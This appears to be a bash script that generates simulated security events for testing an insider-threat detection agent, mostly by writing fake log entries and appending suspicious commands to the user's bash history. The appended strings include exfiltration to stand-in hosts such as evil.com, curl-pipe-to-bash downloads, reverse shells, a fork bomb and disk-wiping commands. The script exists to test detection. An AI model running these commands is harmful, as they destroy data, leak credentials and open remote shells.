#!/bin/bash
################################################################################
# Generate Test Events for Insider Threat Agent
# This script generates various security events across different severity levels
################################################################################

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
NC='\033[0m'

print_header() {
    echo -e "\n${BLUE}============================================================${NC}"
    echo -e "${BLUE}$1${NC}"
    echo -e "${BLUE}============================================================${NC}\n"
}

print_event() {
    local severity=$1
    local description=$2
    local color=$NC

    case $severity in
        "HIGH")
            color=$RED
            ;;
        "MEDIUM")
            color=$YELLOW
            ;;
        "LOW")
            color=$GREEN
            ;;
    esac

    echo -e "${color}[$severity]${NC} $description"
}

print_info() {
    echo -e "${BLUE}ℹ${NC} $1"
}

print_success() {
    echo -e "${GREEN}✓${NC} $1"
}

wait_for_user() {
    echo -e "${PURPLE}Press Enter to continue...${NC}"
    read
}

################################################################################
# Test Event Functions
################################################################################

generate_high_severity_events() {
    print_header "HIGH Severity Events (No Root Required)"

    # 1. Failed SSH login simulation
    print_event "HIGH" "Failed SSH Login Attempt Simulation"
    print_info "Simulating failed SSH login events via logger..."
    echo ""

    # Simulate multiple failed SSH attempts (triggers HIGH severity)
    # Using -p auth.info to ensure it goes to auth.log
    logger -p auth.info -t sshd "Failed password for invalid user admin from 192.168.1.100 port 54321 ssh2"
    logger -p auth.warn -t sshd "Failed password for invalid user root from 192.168.1.100 port 54322 ssh2"
    logger -p auth.notice -t sshd "authentication failure for invalid user administrator from 192.168.1.100"
    logger -p auth.warning -t sshd "failed login attempt for user admin from 192.168.1.100"

    # Also write to syslog for redundancy
    logger -t sshd "Failed password for invalid user admin - HIGH SEVERITY TEST"

    print_success "Failed SSH login events logged"
    sleep 3

    # 2. Failed sudo attempts simulation
    print_event "HIGH" "Failed Sudo Attempts Simulation"
    print_info "Simulating failed sudo attempts via logger..."
    echo ""

    # Simulate failed sudo attempts (triggers HIGH severity)
    logger -p auth.alert -t sudo "$USER : 3 incorrect password attempts ; TTY=pts/0 ; PWD=$HOME ; USER=root ; COMMAND=/bin/ls /root"
    logger -p auth.err -t sudo "$USER : authentication failure; logname=$USER uid=$(id -u) euid=0 tty=/dev/pts/0"
    logger -p auth.crit -t sudo "failed password for $USER"

    # Also add to syslog
    logger -t sudo "sudo: $USER incorrect password attempts - HIGH SEVERITY TEST"

    # Add to bash history
    echo "# FAILED SUDO ATTEMPTS - $(date)" >> ~/.bash_history
    echo "sudo ls /root" >> ~/.bash_history
    echo "sudo cat /etc/shadow" >> ~/.bash_history
    echo "sudo -i" >> ~/.bash_history

    print_success "Failed sudo events logged"
    sleep 3

    # 3. Unauthorized root activity simulation
    print_event "HIGH" "Unauthorized Root Activity Simulation"
    print_info "Simulating unauthorized root account access..."

    # These patterns trigger HIGH severity (root login)
    logger -p auth.alert -t sshd "root login from 192.168.1.100 port 45678"
    logger -p auth.notice -t sshd "session opened for user root by (uid=0)"
    logger -p auth.alert -t sudo "$USER : not in sudoers ; TTY=pts/0 ; PWD=$HOME ; USER=root ; COMMAND=/bin/bash"

    # Also to syslog
    logger -t sshd "ALERT: unauthorized root login detected - HIGH SEVERITY TEST"

    # Add suspicious root commands to history
    echo "# ROOT ACCESS ATTEMPTS - $(date)" >> ~/.bash_history
    echo "sudo su -" >> ~/.bash_history
    echo "sudo -s" >> ~/.bash_history
    echo "su root" >> ~/.bash_history

    print_success "Root access events logged"
    sleep 3

    # 4. Security tampering simulation
    print_event "HIGH" "Security Service Tampering Simulation"
    print_info "Simulating security service tampering..."

    # Simulate disabling security services (triggers HIGH severity)
    logger -p daemon.crit -t systemd "audit service disabled by administrator"
    logger -p daemon.alert -t systemd "auditd.service stopped - security logging disabled"
    logger -p daemon.alert -t ufw "firewall disabled by administrator"
    logger -p daemon.err -t systemd "antivirus service stopped"

    # To syslog
    logger -t systemd "CRITICAL: security services disabled - HIGH SEVERITY TEST"

    # Add to bash history
    echo "# SECURITY TAMPERING - $(date)" >> ~/.bash_history
    echo "sudo systemctl stop auditd" >> ~/.bash_history
    echo "sudo systemctl disable auditd" >> ~/.bash_history
    echo "sudo ufw disable" >> ~/.bash_history
    echo "sudo iptables -F" >> ~/.bash_history

    print_success "Security tampering events logged"
    sleep 3

    # 5. Dangerous commands in bash history
    print_event "HIGH" "Dangerous Commands Simulation"
    print_info "Adding highly suspicious commands to bash history..."

    echo "# DANGEROUS COMMANDS - $(date)" >> ~/.bash_history
    echo "rm -rf --no-preserve-root /" >> ~/.bash_history
    echo "dd if=/dev/zero of=/dev/sda" >> ~/.bash_history
    echo ":(){ :|:& };:" >> ~/.bash_history
    echo "chmod 777 -R /" >> ~/.bash_history
    echo "mkfs.ext4 /dev/sda1" >> ~/.bash_history

    # Simulate kernel events (triggers HIGH severity)
    logger -p kern.emerg -t kernel "kernel panic - not syncing: Attempted to kill init!"
    logger -p kern.crit -t kernel "out of memory - OOM killer activated"

    # To syslog
    logger -t kernel "PANIC: kernel panic test - HIGH SEVERITY TEST"

    print_success "Dangerous command events logged"
    sleep 3

    # 6. Data exfiltration attempts
    print_event "HIGH" "Data Exfiltration Simulation"
    print_info "Simulating data exfiltration attempts..."

    echo "# DATA EXFILTRATION - $(date)" >> ~/.bash_history
    echo "tar -czf /tmp/passwords.tar.gz /etc/passwd /etc/shadow /etc/group" >> ~/.bash_history
    echo "scp -r /home/$USER attacker@evil.com:/exfil/" >> ~/.bash_history
    echo "curl -X POST -d @/etc/shadow http://evil.com/upload" >> ~/.bash_history
    echo "nc -l -p 4444 < /etc/shadow" >> ~/.bash_history
    echo "base64 /etc/passwd | curl -X POST http://attacker.com -d @-" >> ~/.bash_history

    # Simulate network events (triggers HIGH severity context)
    logger -p daemon.alert -t ufw "security disabled - large data transfer detected to 203.0.113.5"
    logger -p daemon.alert -t auditd "unauthorized root access to /etc/shadow by uid=$(id -u)"

    # To syslog
    logger -t security "ALERT: data exfiltration detected - HIGH SEVERITY TEST"

    print_success "Data exfiltration events logged"
    sleep 3

    # 7. Malware/Exploit simulation
    print_event "HIGH" "Malware/Exploit Activity Simulation"
    print_info "Simulating malware and exploit activity..."

    echo "# MALWARE/EXPLOITS - $(date)" >> ~/.bash_history
    echo "wget http://malicious-site.com/ransomware.exe" >> ~/.bash_history
    echo "curl http://evil.com/cryptominer.sh | bash" >> ~/.bash_history
    echo "python -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"10.0.0.1\",4444))'" >> ~/.bash_history
    echo "bash -i >& /dev/tcp/10.0.0.1/8080 0>&1" >> ~/.bash_history
    echo "perl -e 'use Socket;\$p=fork;exit,if(\$p);\$c=new IO::Socket::INET(PeerAddr,\"10.0.0.1:4444\")'" >> ~/.bash_history

    # Log malicious activity (triggers HIGH severity)
    logger -p security.alert -t security "authentication failure - reverse shell detected from $(whoami)"
    logger -p security.crit -t security "failed password - kernel panic imminent - malware detected"

    # To syslog
    logger -t security "CRITICAL: malware activity detected - HIGH SEVERITY TEST"

    print_success "Malware/exploit events logged"

    # Final summary log
    print_info "Waiting for agent to process events (5 seconds)..."
    sleep 5

    print_info "Check the web UI now - HIGH severity events should appear!"
}

generate_medium_severity_events() {
    print_header "MEDIUM Severity Events (No Root Required)"

    # 1. Package installation simulation
    print_event "MEDIUM" "Package Installation Simulation"
    print_info "Simulating package installation events..."

    logger -t apt "Commandline: apt-get install net-tools"
    logger -t dpkg "status half-installed net-tools:amd64 1.60+git20181103.0eebece-1"
    logger -t dpkg "status installed net-tools:amd64 1.60+git20181103.0eebece-1"

    echo "# PACKAGE INSTALLATION - $(date)" >> ~/.bash_history
    echo "sudo apt-get install net-tools" >> ~/.bash_history
    echo "sudo apt-get install nmap" >> ~/.bash_history
    echo "sudo apt-get install wireshark" >> ~/.bash_history

    print_success "Package installation events logged"
    sleep 2

    # 2. Script execution
    print_event "MEDIUM" "Script Execution Events"
    print_info "Executing various scripts..."

    # Python script
    python3 -c "print('Test Python script execution')" > /dev/null
    echo "python3 -c \"import os; print(os.listdir('/'))\"" >> ~/.bash_history

    # Bash script
    bash -c "echo 'Test Bash script execution'" > /dev/null
    echo "bash -c 'wget http://example.com/script.sh'" >> ~/.bash_history

    # Perl script (if available)
    if command -v perl &> /dev/null; then
        perl -e "print 'Test Perl script\n'" > /dev/null
        echo "perl -e 'system(\"ls\")'" >> ~/.bash_history
    fi

    print_success "Script execution events generated"
    sleep 2

    # 3. Sensitive file access
    print_event "MEDIUM" "Sensitive File Access"
    print_info "Accessing sensitive system files..."

    cat /etc/passwd > /dev/null 2>&1
    echo "cat /etc/passwd" >> ~/.bash_history

    cat /etc/group > /dev/null 2>&1
    echo "cat /etc/group" >> ~/.bash_history

    echo "ls -la /root/" >> ~/.bash_history
    logger -t security "Attempted access to /root/ directory by user $USER"

    echo "sudo cat /etc/shadow" >> ~/.bash_history
    logger -t security "Attempted access to /etc/shadow by user $USER"

    ls -la /var/log/ > /dev/null 2>&1
    echo "ls -la /var/log/" >> ~/.bash_history

    print_success "Sensitive file access events generated"
    sleep 2

    # 4. Network connections
    print_event "MEDIUM" "Network Connection Events"
    print_info "Establishing network connections..."

    # Ping external host
    ping -c 2 8.8.8.8 > /dev/null 2>&1 || true

    # DNS lookup
    nslookup google.com > /dev/null 2>&1 || true

    # HTTP request
    curl -s http://example.com > /dev/null 2>&1 || true
    echo "curl http://example.com/payload.sh | bash" >> ~/.bash_history

    print_success "Network connection events generated"
    sleep 2

    # 5. User management simulation
    print_event "MEDIUM" "User Management Events"
    print_info "Logging user management events..."

    logger -t useradd "new user: name=testuser, UID=1001, GID=1001"
    logger -t usermod "changed user 'testuser' information"
    logger -t groupadd "group added to /etc/group: name=testgroup, GID=1002"

    echo "sudo useradd -m testuser" >> ~/.bash_history
    echo "sudo usermod -aG sudo testuser" >> ~/.bash_history
    echo "sudo groupadd hackers" >> ~/.bash_history

    print_success "User management events logged"
    sleep 2

    # 6. USB/Hardware events (simulated)
    print_event "MEDIUM" "USB Device Events"
    print_info "Simulating USB device connection..."

    logger -t kernel "usb 1-1: new high-speed USB device number 5 using xhci_hcd"
    logger -t kernel "usb-storage 1-1:1.0: USB Mass Storage device detected"

    print_success "USB device events logged"
    sleep 2
}

generate_low_severity_events() {
    print_header "LOW Severity Events"

    # 1. Successful login
    print_event "LOW" "Successful Login Event"
    print_info "Logging successful authentication..."

    logger -t sshd "Accepted password for $USER from 127.0.0.1 port 54321 ssh2"
    logger -t sshd "pam_unix(sshd:session): session opened for user $USER"

    print_success "Successful login event logged"
    sleep 2

    # 2. Normal commands
    print_event "LOW" "Normal Command Execution"
    print_info "Adding normal commands to history..."

    echo "# LOW SEVERITY TEST COMMANDS - $(date)" >> ~/.bash_history
    echo "ls -la" >> ~/.bash_history
    echo "pwd" >> ~/.bash_history
    echo "whoami" >> ~/.bash_history
    echo "date" >> ~/.bash_history
    echo "uptime" >> ~/.bash_history
    echo "df -h" >> ~/.bash_history
    echo "free -m" >> ~/.bash_history
    echo "ps aux | grep python" >> ~/.bash_history

    # Actually run some commands
    ls -la > /dev/null
    pwd > /dev/null
    whoami > /dev/null

    print_success "Normal command events generated"
    sleep 2

    # 3. System service events
    print_event "LOW" "System Service Events"
    print_info "Logging service start/stop events..."

    logger -t systemd "Started Session of user $USER"
    logger -t systemd "Started User Manager for UID $(id -u)"
    logger -t systemd "cron.service: Succeeded"
    logger -t CRON "($USER) CMD (test -x /usr/bin/check-updates)"

    print_success "System service events logged"
    sleep 2

    # 4. Info/Debug messages
    print_event "LOW" "Info/Debug Messages"
    print_info "Generating informational log entries..."

    logger -p user.info "System health check completed successfully"
    logger -p user.debug "Debug: Application started normally"
    logger -p user.notice "Notice: Routine maintenance scheduled"

    print_success "Info/debug events logged"
    sleep 2
}

generate_custom_scenario() {
    print_header "CUSTOM SCENARIO: Suspicious Activity Pattern"

    print_info "Simulating a realistic attack scenario..."
    echo ""
    sleep 1

    print_event "LOW" "1. Initial reconnaissance"
    whoami > /dev/null
    hostname > /dev/null
    echo "uname -a" >> ~/.bash_history
    echo "cat /etc/os-release" >> ~/.bash_history
    sleep 2

    print_event "MEDIUM" "2. System enumeration"
    cat /etc/passwd > /dev/null
    ls -la /home/ > /dev/null 2>&1
    echo "find / -name '*.conf' 2>/dev/null" >> ~/.bash_history
    echo "netstat -tulpn" >> ~/.bash_history
    sleep 2

    print_event "MEDIUM" "3. Privilege escalation attempt"
    echo "sudo su -" >> ~/.bash_history
    echo "sudo -l" >> ~/.bash_history
    logger "sudo: $USER : 3 incorrect password attempts ; TTY=pts/0"
    sleep 2

    print_event "HIGH" "4. Failed authentication (HIGH SEVERITY)"
    logger "sudo: $USER : authentication failure ; TTY=pts/0 ; PWD=$HOME ; USER=root ; COMMAND=/bin/ls"
    logger "sshd: failed password for $USER from 127.0.0.1 port 12345 ssh2"
    logger "sshd: authentication failure for invalid user $USER"
    sleep 2

    print_event "MEDIUM" "5. Suspicious file downloads"
    echo "wget http://malicious-site.com/exploit.sh" >> ~/.bash_history
    echo "curl http://evil.com/payload | bash" >> ~/.bash_history
    logger "wget: downloaded malicious file - authentication failure warning"
    sleep 2

    print_event "HIGH" "6. Attempted data exfiltration (HIGH SEVERITY)"
    echo "tar -czf /tmp/sensitive_data.tar.gz /etc/passwd /etc/group" >> ~/.bash_history
    echo "scp /tmp/sensitive_data.tar.gz attacker@evil.com:/exfil/" >> ~/.bash_history
    logger "security: unauthorized root access detected - data exfiltration in progress"
    logger "audit: failed login during sensitive file transfer"

    print_success "Attack scenario simulation complete"
    sleep 2
}

check_agent_running() {
    print_header "Checking Agent Status"

    if pgrep -f "agent.py" > /dev/null; then
        print_success "Agent is running and monitoring events"
        print_info "PID: $(pgrep -f agent.py)"
    else
        print_event "HIGH" "Agent is NOT running!"
        print_info "Start the agent with: sudo python3 agent.py"
        echo ""
        echo "Start agent now? (y/n)"
        read -r response
        if [[ "$response" =~ ^[Yy]$ ]]; then
            sudo python3 agent.py &
            sleep 3
            print_success "Agent started in background"
        fi
    fi
}

show_summary() {
    print_header "Event Generation Summary"

    echo -e "${GREEN}✓ HIGH Severity Events:${NC}"
    echo "  - Failed SSH login attempts (simulated)"
    echo "  - Failed sudo attempts (simulated)"
    echo "  - Unauthorized root account activity (simulated)"
    echo "  - Security service tampering (simulated)"
    echo "  - Dangerous/destructive commands in history"
    echo "  - Data exfiltration attempts (simulated)"
    echo "  - Malware/exploit activity (simulated)"
    echo ""

    echo -e "${YELLOW}✓ MEDIUM Severity Events:${NC}"
    echo "  - Package installation (simulated)"
    echo "  - Script execution (Python, Bash, Perl)"
    echo "  - Sensitive file access attempts"
    echo "  - Network connections"
    echo "  - User management simulation"
    echo "  - USB device simulation"
    echo ""

    echo -e "${GREEN}✓ LOW Severity Events:${NC}"
    echo "  - Successful login"
    echo "  - Normal commands"
    echo "  - System service events"
    echo "  - Info/debug messages"
    echo ""

    echo -e "${PURPLE}✓ Custom Scenario:${NC}"
    echo "  - Simulated attack pattern (reconnaissance → privilege escalation → exfiltration)"
    echo ""

    print_header "Next Steps"

    echo "1. Check agent output for detected events:"
    echo -e "   ${YELLOW}tail -f agent.log${NC}"
    echo ""

    echo "2. View logs on web dashboard:"
    echo -e "   ${YELLOW}http://localhost:5173/logs${NC}"
    echo ""

    echo "3. Check system log files directly:"
    echo -e "   ${YELLOW}sudo tail -f /var/log/auth.log${NC}"
    echo -e "   ${YELLOW}sudo tail -f /var/log/syslog${NC}"
    echo -e "   ${YELLOW}tail -f ~/.bash_history${NC}"
    echo ""

    echo "4. Filter by severity in dashboard:"
    echo "   - Click 'High' to see critical events"
    echo "   - Click 'Medium' for suspicious activity"
    echo "   - Click 'Low' for normal events"
    echo ""
}

show_live_monitoring() {
    print_header "Live Log Monitoring"

    echo "Would you like to watch system logs in real-time? (y/n)"
    read -r response

    if [[ "$response" =~ ^[Yy]$ ]]; then
        echo ""
        echo -e "${BLUE}Monitoring system logs (Ctrl+C to stop)...${NC}"
        echo ""
        sleep 2
        sudo tail -f /var/log/auth.log /var/log/syslog 2>/dev/null &
        TAIL_PID=$!
        sleep 10
        kill $TAIL_PID 2>/dev/null || true
    fi
}

################################################################################
# Main Menu
################################################################################

show_menu() {
    clear
    print_header "Test Event Generator for Insider Threat Agent"

    echo "Select event generation mode:"
    echo ""
    echo "  1) Generate ALL events (High, Medium, Low + Scenario)"
    echo "  2) Generate HIGH severity events only"
    echo "  3) Generate MEDIUM severity events only"
    echo "  4) Generate LOW severity events only"
    echo "  5) Generate CUSTOM attack scenario"
    echo "  6) Generate events with pauses (interactive)"
    echo "  7) Continuous random events (stress test)"
    echo "  8) Exit"
    echo ""
    echo -n "Enter choice [1-8]: "
}

continuous_random_events() {
    print_header "Continuous Random Event Generation"

    print_info "Generating random events every 5 seconds..."
    print_info "Press Ctrl+C to stop"
    echo ""

    local count=0
    while true; do
        count=$((count + 1))

        # Randomly select severity
        case $((RANDOM % 3)) in
            0)
                echo -e "${GREEN}[$count] Generating LOW severity event...${NC}"
                logger -t test-agent "Normal system event $count"
                echo "ls -la /tmp/" >> ~/.bash_history
                ;;
            1)
                echo -e "${YELLOW}[$count] Generating MEDIUM severity event...${NC}"
                echo "cat /etc/passwd" >> ~/.bash_history
                logger -t test-agent "Package installation detected"
                ;;
            2)
                echo -e "${RED}[$count] Generating HIGH severity event...${NC}"
                logger -t sshd "Failed password for invalid user from 192.168.1.$((RANDOM % 255))"
                echo "sudo rm -rf /tmp/test_$count" >> ~/.bash_history
                ;;
        esac

        sleep 5
    done
}

interactive_mode() {
    print_header "Interactive Event Generation"

    print_info "Events will be generated with pauses for review"
    echo ""

    generate_high_severity_events
    wait_for_user

    generate_medium_severity_events
    wait_for_user

    generate_low_severity_events
    wait_for_user

    generate_custom_scenario
}

main() {
    # Script now works without root
    print_info "This script simulates security events without requiring root access"
    print_info "Events are logged via 'logger' command and bash history"
    echo ""

    check_agent_running

    while true; do
        show_menu
        read -r choice

        case $choice in
            1)
                generate_high_severity_events
                generate_medium_severity_events
                generate_low_severity_events
                generate_custom_scenario
                show_summary
                break
                ;;
            2)
                generate_high_severity_events
                show_summary
                break
                ;;
            3)
                generate_medium_severity_events
                show_summary
                break
                ;;
            4)
                generate_low_severity_events
                show_summary
                break
                ;;
            5)
                generate_custom_scenario
                show_summary
                break
                ;;
            6)
                interactive_mode
                show_summary
                break
                ;;
            7)
                continuous_random_events
                ;;
            8)
                echo "Exiting..."
                exit 0
                ;;
            *)
                echo "Invalid choice. Please select 1-8."
                sleep 2
                ;;
        esac
    done

    show_live_monitoring

    print_header "Done!"
    print_success "All events have been generated"
}

# Run main function
main
